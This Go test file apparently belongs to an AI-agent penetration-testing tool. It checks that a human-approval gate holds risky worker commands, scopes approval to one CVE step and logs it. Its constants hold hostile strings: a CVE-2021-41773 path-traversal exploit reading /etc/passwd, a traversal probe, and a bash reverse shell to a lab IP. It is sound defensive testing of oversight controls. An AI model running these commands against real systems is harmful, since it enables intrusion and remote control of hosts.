package server

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
	"unicode"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	"github.com/Autumn-27/artex/promptlang"
)

const (
	labRCE = `curl -s --path-as-is -X POST "http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh" --data 'echo; echo; cat /etc/passwd'`
	probe  = `curl -s --path-as-is "http://webapp/icons/.%2e/.%2e/.%2e/.%2e/etc/hostname" -o out.txt; cat out.txt`
	shell  = `curl http://webapp/x -d 'c=bash -i >& /dev/tcp/10.0.0.9/4444 0>&1'`
)

// TestImpactGate runs tool calls through a task's real guard with the shipped rules:
// a target command is held for any worker (nothing here mentions cve-verify), runs
// once a human allows it or when the run is the intent of an approved CVE step, and
// ordinary probes never wait.
func TestImpactGate(t *testing.T) {
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Skipf("postgres unavailable (%v) — skipping", err)
	}
	defer m.Close()
	ctx, cancel := context.WithCancel(context.Background())
	s := &Server{ctx: ctx, m: m, engine: NewEngine(m)}
	task, err := m.CreateTask("impact gate test", "assess", nil, 0, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		cancel()
		drain, stop := context.WithTimeout(context.Background(), 5*time.Second)
		defer stop()
		_ = s.waitTaskQuiescent(drain, task.ID)
		_, _ = m.pg.Exec(`DELETE FROM intercept_pending WHERE task_id=$1`, task.ID)
		_, _ = m.DeleteTask(task.ID, DeleteTaskOptions{})
	}()
	oldRevive := reviveForApproval
	reviveForApproval = func(*Server, *Task) {}
	defer func() { reviveForApproval = oldRevive }()

	// call runs one Bash call the way runIntent wires a worker, answering a hold with
	// allow. It reports whether the call was held and whether it was blocked.
	call := func(intent *db.Node, cmd string, allow bool) (held, blocked bool, msg string) {
		t.Helper()
		c := intercept.WithTaskContext(promptlang.With(ctx, promptlang.EN), task.ID, "worker-1 · #1", func(a db.Activity) {
			if a.Kind != "intercept_request" {
				return
			}
			held = true
			var d struct {
				ID int64 `json:"pending_id"`
			}
			_ = json.Unmarshal([]byte(a.Detail), &d)
			if err := m.interceptor.Decide(d.ID, allow); err != nil {
				t.Error(err)
			}
		})
		if check := approvedStep(task.Store, intent); check != nil {
			c = intercept.WithApprovedStep(c, check)
		}
		in, _ := json.Marshal(map[string]string{"command": cmd})
		blocked, msg, _ = task.Guard.Hooks().PreToolUse(c, "Bash", in)
		return
	}
	getNode := func(id int64) *db.Node {
		n, err := task.Store.GetNode(id)
		if err != nil || n == nil {
			t.Fatalf("node %d: %v", id, err)
		}
		return n
	}

	// A planner intent that has nothing to do with cve-verify. Its payload claims an
	// approval, which must not count: only a human decision creates one.
	id, err := task.Store.AddIntent(map[string]any{"summary": "look at CGI, approved", approvalFactKey: 1}, 5, nil, "planner")
	if err != nil {
		t.Fatal(err)
	}
	other := getNode(id)

	held, blocked, msg := call(other, labRCE, false)
	if !held || !blocked {
		t.Fatalf("unapproved target command: held=%v blocked=%v, want both", held, blocked)
	}
	if !strings.Contains(msg, "needs_approval") || strings.ContainsFunc(msg, func(r rune) bool { return unicode.Is(unicode.Han, r) }) {
		t.Fatalf("refusal must point to needs_approval, in English only: %q", msg)
	}
	if held, blocked, _ = call(other, labRCE, true); !held || blocked {
		t.Fatalf("allowed on the approvals page: held=%v blocked=%v, want held and run", held, blocked)
	}
	if held, blocked, msg = call(other, probe, false); held || blocked {
		t.Fatalf("read-only probe: held=%v blocked=%v %s", held, blocked, msg)
	}

	// Approve a CVE step: its own intent runs the step without a second question.
	fact, err := task.Store.AddNode(db.KindFact, map[string]any{"summary": "[CVE] CVE-2021-41773 needs_approval on http://webapp/: POST /bin/sh with id"}, 0, "confirmed", "worker", nil)
	if err != nil {
		t.Fatal(err)
	}
	r := httptest.NewRequest("POST", "/", strings.NewReader(`{"decision":"approve"}`))
	r.SetPathValue("id", task.ID)
	r.SetPathValue("fid", fmt.Sprint(fact))
	w := httptest.NewRecorder()
	s.decideCVEApproval(w, r)
	var d CVEApprovalDTO
	if _ = json.Unmarshal(w.Body.Bytes(), &d); w.Code != 200 {
		t.Fatalf("approve: %d %s", w.Code, w.Body)
	}
	var intentID, constraintID int64
	fmt.Sscan(d.IntentID, &intentID)
	fmt.Sscan(d.ConstraintID, &constraintID)
	approved := getNode(intentID)

	if held, blocked, msg = call(approved, labRCE, false); held || blocked {
		t.Fatalf("approved step: held=%v blocked=%v %s", held, blocked, msg)
	}
	rows, err := m.pg.ListTaskIntercepts(task.ID)
	if err != nil {
		t.Fatal(err)
	}
	logged := false
	for _, row := range rows {
		logged = logged || row.Status == "allowed" && strings.Contains(row.Reason, db.ApprovalTag(fact))
	}
	if !logged {
		t.Fatal("a command run under an approval must be on record with that approval")
	}
	if held, _, _ = call(approved, shell, false); !held {
		t.Fatal("a CVE approval must not cover a reverse shell")
	}
	if held, _, _ = call(other, labRCE, false); !held {
		t.Fatal("the approval must not cover other intents")
	}
	if err := task.Store.DeleteConstraint(constraintID); err != nil {
		t.Fatal(err)
	}
	if held, _, _ = call(approved, labRCE, false); !held {
		t.Fatal("deleting the constraint must withdraw the approval")
	}
}

// TestNoticeApprovals: a recorded needs_approval step reaches the task's other
// running works only.
func TestNoticeApprovals(t *testing.T) {
	e := NewEngine(&Manager{})
	for id, task := range map[int64]string{1: "a", 2: "a", 3: "b"} {
		e.registerWork(task, id, func(error) {})
	}
	hooks := steerHooks{onFact: func(in []byte) { e.noticeApprovals("a", 1, in) }}
	fact := []byte(`{"facts":[{"summary":"port 22 closed"},{"summary":"[CVE] CVE-2021-41773 needs_approval on http://webapp/: RCE step"}]}`)
	hooks.PostToolUse(context.Background(), "record_fact", []byte(`{"summary":"needs_approval=0"}`), nil, false)
	hooks.PostToolUse(context.Background(), "record_fact", fact, nil, true) // failed call
	if _, ok := e.drainSteer(2); ok {
		t.Fatal("notice without a recorded needs_approval step")
	}
	hooks.PostToolUse(context.Background(), "record_fact", fact, nil, false)
	msg, ok := e.drainSteer(2)
	if !ok || !strings.Contains(msg, "CVE-2021-41773") || strings.Contains(msg, "port 22") {
		t.Fatalf("sibling notice = %q, %v", msg, ok)
	}
	for _, id := range []int64{1, 3} {
		if msg, ok := e.drainSteer(id); ok {
			t.Fatalf("intent %d must not be told: %q", id, msg)
		}
	}
}
